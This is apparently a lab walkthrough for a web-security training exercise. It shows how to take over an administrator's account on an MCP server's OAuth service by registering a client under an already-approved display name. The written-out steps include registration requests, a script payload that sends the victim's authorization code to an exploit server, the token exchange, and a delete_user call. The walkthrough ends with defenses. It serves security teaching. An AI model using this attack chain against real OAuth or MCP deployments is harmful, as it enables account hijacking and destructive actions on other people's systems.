# Lab 06 — MCP OAuth account takeover via dynamic client registration

> **—** · [Official lab](https://portswigger.net/web-security/mcp/lab-mcp-oauth-account-takeover-via-dynamic-client-registration)

**Entry points:** `/oauth/register`, consent remembered by client name · **Technique:** stolen authorization code + PKCE

## Goal

The MCP server at `/mcp` is protected by its own OAuth authorization server.
Any MCP client can register itself via **dynamic client registration**. The
official desktop app "Shop Assistant" is registered and the administrator has
already approved it. Obtain an access token for the administrator's account
and use it to delete the user `carlos`.

Two flaws combine: registered clients may use any redirect URI, and consent is
remembered by the client's **display name** instead of its `client_id`.

## Solution

### Map the authorization server

1. Send a `tools/list` request to `/mcp` without a token. The `401` response's
   `WWW-Authenticate` header points to `/.well-known/oauth-protected-resource`.
2. Fetch that, then the authorization server metadata at
   `/.well-known/oauth-authorization-server`. Note the
   `registration_endpoint`, `authorization_endpoint`, and `token_endpoint`.
   Only the `S256` PKCE method is supported.
3. Register a test client with a redirect URI on your exploit server — the
   server accepts it even though it isn't a loopback address:

```
POST /oauth/register HTTP/1.1
Content-Type: application/json

{"client_name":"Test client","redirect_uris":["https://YOUR-EXPLOIT-SERVER-ID.exploit-server.net/callback"]}
```

4. Pick a PKCE code verifier and compute its S256 challenge, e.g. verifier
   `dBjftJeZ4CVP-mB92K27uhbUJU1p1r_wW1gFWFOEjXk` →
   challenge `E9Melhoa2OwvFrEMTJguCHaoeK1t8URWbuGJSstw-cM`.
5. Log in as `wiener:peter`, approve your test client at the authorization
   endpoint, restart the flow — no second consent prompt.
6. Register a second client with the **same `client_name`** and visit the
   authorization endpoint with its `client_id` — no consent prompt. Consent is
   keyed on the display name, which any client can choose.

### Steal the administrator's authorization code

7. Register a client named `Shop Assistant` (the name the administrator
   already approved) with your exploit-server redirect URI; note the `client_id`.
8. On the exploit server, deliver this body to the victim:

```
<script>
location = 'https://YOUR-LAB-ID.web-security-academy.net/oauth/authorize?response_type=code&client_id=YOUR-CLIENT-ID&redirect_uri=https://YOUR-EXPLOIT-SERVER-ID.exploit-server.net/callback&state=1&code_challenge=E9Melhoa2OwvFrEMTJguCHaoeK1t8URWbuGJSstw-cM&code_challenge_method=S256';
</script>
```

9. Click **Deliver exploit to victim**, open the **Access log**, find the
   victim's `/callback` request, and copy its `code` parameter. Because your
   client shares the approved name, the consent screen is skipped and the
   administrator's code goes straight to your exploit server.

### Take over the administrator's account

10. Exchange the stolen code using your PKCE verifier:

```
POST /oauth/token HTTP/1.1
Content-Type: application/x-www-form-urlencoded

grant_type=authorization_code&code=STOLEN-CODE&client_id=YOUR-CLIENT-ID&redirect_uri=https://YOUR-EXPLOIT-SERVER-ID.exploit-server.net/callback&code_verifier=dBjftJeZ4CVP-mB92K27uhbUJU1p1r_wW1gFWFOEjXk
```

11. Send `initialize` to `/mcp` with the access token as
    `Authorization: Bearer`, then call `get_account_details` to confirm you are
    the `administrator`.
12. Call `delete_user`:

```
{"jsonrpc":"2.0","id":3,"method":"tools/call","params":{"name":"delete_user","arguments":{"username":"carlos"}}}
```

The user `carlos` is deleted — lab solved.

## Notes

- **PKCE doesn't save you here**: the attacker registers the client, so they
  legitimately know the verifier — a stolen code can still be exchanged.
- Defenses: restrict dynamic-client-registration redirect URIs (loopback
  only), and key consent grants on `client_id` (or verified client identity),
  never on a free-text display name.
- Chain to remember: DCR → attacker-named client → skipped consent → code
  delivery to attacker URI → token → MCP server as admin.
